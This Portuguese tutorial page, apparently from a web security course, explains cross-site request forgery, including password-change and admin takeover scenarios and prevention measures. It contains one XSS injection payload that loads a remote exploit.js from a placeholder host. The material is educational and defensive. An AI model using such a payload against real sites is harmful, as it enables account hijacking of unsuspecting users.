# Cross-Site Request Forgery (CSRF)

Tags: Front End Vulnerabillities
Página: 10

O terceiro tipo de vulnerabilidade de front end causada por entrada de usuário não filtrada é Cross-Site Request Forgery (CSRF). Ataques CSRF podem utilizar vulnerabilidades XSS para realizar determinadas consultas e chamadas de API em um aplicativo da web no qual a vítima está atualmente autenticada. Isso permitiria que o atacante realizasse ações como o usuário autenticado. Também pode utilizar outras vulnerabilidades para realizar as mesmas funções, como a utilização de parâmetros HTTP para ataques.

Um ataque CSRF comum para obter acesso com privilégios mais elevados a um aplicativo da web é criar um payload JavaScript que muda automaticamente a senha da vítima para o valor definido pelo atacante. Uma vez que a vítima visualiza o payload na página vulnerável (por exemplo, um comentário malicioso contendo o payload CSRF JavaScript), o código JavaScript seria executado automaticamente. Ele usaria a sessão logada da vítima para alterar sua senha. Uma vez feito isso, o atacante pode fazer login na conta da vítima e controlá-la.

CSRF também pode ser utilizado para atacar administradores e obter acesso às suas contas. Administradores geralmente têm acesso a funções sensíveis, que às vezes podem ser usadas para atacar e obter controle sobre o servidor back-end (dependendo da funcionalidade fornecida aos administradores dentro de um determinado aplicativo da web). Seguindo este exemplo, em vez de usar código JavaScript que retornaria o cookie da sessão, carregaríamos um arquivo .js (JavaScript) remoto, da seguinte forma:

```html
"><script src=//www.example.com/exploit.js></script>
```

O arquivo exploit.js conteria o código JavaScript malicioso que altera a senha do usuário. Desenvolver o exploit.js neste caso requer conhecimento do procedimento de alteração de senha deste aplicativo da web e APIs. O atacante precisaria criar código JavaScript que replicasse a funcionalidade desejada e a executasse automaticamente (ou seja, código JavaScript que altera nossa senha para este aplicativo da web específico).

Prevenção
Embora deva haver medidas no backend para detectar e filtrar a entrada do usuário, também é sempre importante filtrar e sanitizar a entrada do usuário no front end antes que ela chegue ao backend, especialmente se este código puder ser exibido diretamente no lado do cliente sem comunicação com o backend. Dois controles principais devem ser aplicados ao aceitar a entrada do usuário:

| **Type** | **Description** |
| --- | --- |
| `Sanitization` | Removing special characters and non-standard characters from user input before displaying it or storing it. |
| `Validation` | Ensuring that submitted user input matches the expected format (i.e., submitted email matched email format) |

Uma vez que sanitizamos e/ou validamos a entrada do usuário e a saída exibida, devemos ser capazes de prevenir ataques como Injeção de HTML, XSS ou CSRF. Outra solução seria implementar um firewall de aplicativo da web (WAF), que deve ajudar a prevenir tentativas de injeção automaticamente. No entanto, deve-se observar que soluções WAF podem potencialmente ser contornadas, então os desenvolvedores devem seguir as melhores práticas de codificação e não apenas confiar em um dispositivo para detectar/bloquear ataques.

Quanto ao CSRF, muitos navegadores modernos têm medidas anti-CSRF embutidas, que impedem a execução automática de código JavaScript. Além disso, muitos aplicativos da web modernos têm medidas anti-CSRF, incluindo certos cabeçalhos e flags HTTP que podem impedir solicitações automatizadas (ou seja, token anti-CSRF, ou http-only/X-XSS-Protection). Certas outras medidas podem ser tomadas a partir de um nível funcional, como exigir que o usuário insira sua senha antes de alterá-la. Muitas dessas medidas de segurança podem ser contornadas, e, portanto, esses tipos de vulnerabilidades ainda podem representar uma grande ameaça para os usuários de um aplicativo da web. É por isso que essas precauções só devem ser usadas como uma medida secundária, e os desenvolvedores sempre devem garantir que seu código não seja vulnerável a nenhum desses ataques.

Este Cross-Site Request Forgery Prevention Cheat Sheet da OWASP discute o ataque e medidas de prevenção com mais detalhes.